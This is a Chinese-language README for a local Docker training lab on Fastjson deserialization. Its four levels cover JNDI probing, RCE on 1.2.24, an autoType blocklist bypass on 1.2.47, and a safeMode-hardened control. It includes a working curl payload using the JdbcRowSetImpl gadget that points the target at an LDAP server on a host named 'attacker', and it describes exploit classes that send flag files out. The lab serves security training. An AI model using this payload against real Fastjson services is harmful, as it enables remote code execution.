# Fastjson 反序列化靶场

四关，三个 fastjson 版本，一条从「`@type` 到底干了什么」到「safeMode 为什么是根治」的完整链路。
沿用本仓库独立靶场的组织方式：独立 compose / 独立网络 / 独立脚本，不碰根 `docker-compose.yml`。

- 全部端口只绑 `127.0.0.1` —— 19600 和 19601 是真能 RCE 的配置。
- 验证脚本全部 Python 标准库，零 `pip install`。
- 判据在 attacker 的事件日志里，不看目标 HTTP 响应（原因见练习手册第 9 节）。

---

## 起停

```bash
# 起（含构建 + 等服务就绪 + 清空事件）
./fastjson/up.sh

# 每次重新练习前，只清事件、不重启容器
./fastjson/setup.sh

# 停
docker compose -f fastjson/compose.yml down

# 连日志一起清掉
docker compose -f fastjson/compose.yml down -v
```

构建时 1.2.24 用仓库里现成的 jar，1.2.47 / 1.2.83 从 Maven Central 拉（失败自动退阿里云）。
首次构建约 1~2 分钟。

---

## 端口与关卡

| 端口 | 版本 | 关键开关 | 关卡 |
|---|---|---|---|
| 19600 | fastjson 1.2.24 | `trustURLCodebase=true` | L1 JNDI 探测、L2 完整 RCE |
| 19601 | fastjson 1.2.47 | `trustURLCodebase=true` | L3 autoType 黑名单绕过 |
| 19602 | fastjson 1.2.83 | `safeMode=true` | L4 修复对照（打不通才对） |
| 19609 | attacker | — | `/events` `/reset` + LDAP 1389（容器内） |

L3 也开 `trustURLCodebase`，是为了让三关之间唯一的变量只剩 fastjson 版本本身：
L3 考的是「怎么绕过黑名单把类送进反序列化器」，不是 JDK 加固。

---

## 打法

先自己想，卡住了再看脚本：

```bash
python3 fastjson/poc/01_probe.py     # L1：让目标回连 LDAP
python3 fastjson/poc/02_rce.py       # L2：拿 1.2.24 的 flag
python3 fastjson/poc/03_bypass.py    # L3：拿 1.2.47 的 flag
python3 fastjson/poc/04_hardened.py  # L4：确认打不通
python3 fastjson/poc/verify.py       # 一键跑完 4 关
```

也可以纯手工：

```bash
curl -X POST http://127.0.0.1:19600/parse \
  -H 'Content-Type: application/json' \
  --data '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker:1389/probe","autoCommit":true}'

curl -s http://127.0.0.1:19609/events | python3 -m json.tool
```

flag 只有两个：L2 和 L3 各一个。L1 的证据是 LDAP 事件，L4 的证据是「没有 LDAP 事件」。

---

## 目录

```
fastjson/
├── README.md                 本文件
├── Fastjson-练习手册.md        逐层原理 + 错误推理链复盘
├── compose.yml
├── up.sh / setup.sh
├── flags/                    l2.flag / l3.flag
├── deps/                     fastjson-1.2.24.jar
├── app/
│   ├── Dockerfile            三个 JVM 共用一份 class
│   ├── Main.java             唯一触发点：JSON.parseObject(body)
│   └── start.sh              版本 / JVM 开关的差异都在这里
├── attacker/
│   ├── server.py             手写 BER 的 LDAP + HTTP codebase + 事件收集
│   └── exploit/              L2.java / L3.java 恶意工厂类
└── poc/                      4 关脚本 + verify.py + _util.py
```

---

## 安全边界

- 只绑回环地址，容器网络里 `attacker` 这个别名是硬编码在 payload 里的。
- 靶场里的恶意类是教学用的：只读容器内两个 flag 文件并 POST 回本机 attacker。
- 不要在公网机器、公司网络或未授权目标上起这套环境。
